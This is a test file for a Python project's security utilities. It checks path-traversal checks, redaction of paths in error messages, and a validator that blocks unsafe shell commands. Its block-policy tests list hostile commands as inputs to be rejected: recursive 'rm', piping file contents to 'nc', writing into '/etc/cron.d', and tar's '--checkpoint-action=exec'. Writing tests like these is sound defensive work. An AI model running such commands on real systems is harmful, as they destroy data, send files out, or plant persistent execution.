"""Path, error-message and command checks let safe input in and keep the rest out."""

import logging
from pathlib import Path
from unittest.mock import patch

import pytest

from importobot import exceptions
from importobot.core.converter import convert_file
from importobot.utils.command_security import CommandValidator, validate_command_safely
from importobot.utils.validation import sanitize_error_message, validate_safe_path


class TestSafePath:
    """Paths are compared part by part, not as text."""

    def test_two_dots_inside_a_name_are_not_traversal(self, tmp_path: Path) -> None:
        """A file named ``a..b.json`` is an ordinary file."""
        path = tmp_path / "a..b.json"
        assert validate_safe_path(str(path)) == str(path.resolve())

    @pytest.mark.parametrize("path", ["../x", "a/../b", "a\\..\\b", "a/.."])
    def test_parent_components_stay_rejected(self, path: str) -> None:
        """A parent component is refused with either separator."""
        with pytest.raises(exceptions.ValidationError):
            validate_safe_path(path)

    def test_sibling_with_the_same_prefix_is_outside(self, tmp_path: Path) -> None:
        """``base_evil`` is not inside ``base``."""
        base = tmp_path / "base"
        with pytest.raises(exceptions.ValidationError, match="outside"):
            validate_safe_path(str(tmp_path / "base_evil" / "x"), str(base))
        assert validate_safe_path(str(base / "x"), str(base))

    def test_converts_files_named_relative_to_the_parent(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """People may name their own files with ``../``."""
        (tmp_path / "in.json").write_text(
            '{"name": "T", "steps": [{"step": "Open page", "expectedResult": "ok"}]}'
        )
        work = tmp_path / "work"
        work.mkdir()
        monkeypatch.chdir(work)

        convert_file("../in.json", "../out.robot")

        assert "*** Test Cases ***" in (tmp_path / "out.robot").read_text()


@pytest.mark.parametrize(
    ("message", "leaks"),
    [
        ("No file /home/alice/secret/customers.txt here", ["customers", "secret"]),
        (r"No file C:\Users\bob\secrets.txt here", ["bob", "secrets"]),
        ("No file /tmp/session/names here", ["session", "names"]),
    ],
)
def test_whole_path_is_redacted(message: str, leaks: list[str]) -> None:
    """Nothing after the first folder survives, and the sentence does."""
    result = sanitize_error_message(message)
    assert result == "No file [REDACTED] here"
    assert not [leak for leak in leaks if leak in result]


class TestBlockPolicy:
    """The BLOCK policy checks every command in the string."""

    @pytest.mark.parametrize(
        "command",
        [
            "ls ; rm -r /home/x",
            "ls\nrm -r .",
            "ls & rm -r .",
            "ls || rm -r .",
            "cat a | nc host 80",
            "cat a > /etc/cron.d/x",
            "cat <(rm -r x)",
            "tar cf a.tar b --checkpoint-action=exec=id",
            "grep password=hunter2 f",
            "cat ../../secret",
        ],
    )
    def test_rejected(self, command: str) -> None:
        """An unchecked command or a suspicious parameter blocks the string."""
        is_safe, processed, warnings = validate_command_safely(command)
        assert (is_safe, processed) == (False, "")
        assert warnings

    @pytest.mark.parametrize(
        "command", ["ls -la", "make && make test", "cat a | grep b", "git status"]
    )
    def test_allowed(self, command: str) -> None:
        """Chains of allowed commands still pass."""
        is_safe, processed, _ = validate_command_safely(command)
        assert (is_safe, processed) == (True, command)

    def test_checkpoint_action_argument_is_rejected(self) -> None:
        """An argument that runs a program is caught in the argument list too."""
        with patch("subprocess.Popen") as popen:
            success, process, _ = CommandValidator().create_safe_process(
                "tar", ["cf", "a.tar", "b", "--checkpoint-action=exec=id"]
            )
        assert (success, process) == (False, None)
        popen.assert_not_called()

    def test_log_never_holds_the_command(
        self, caplog: pytest.LogCaptureFixture
    ) -> None:
        """Commands carry passwords, so the log only names the program."""
        with caplog.at_level(logging.DEBUG):
            validate_command_safely("grep password=hunter2 f")
            validate_command_safely("rm -rf / hunter2")
            CommandValidator().validate_command_args("rmdir", ["hunter2"])
        assert "hunter2" not in caplog.text
        assert "COMMAND_BLOCKED" in caplog.text
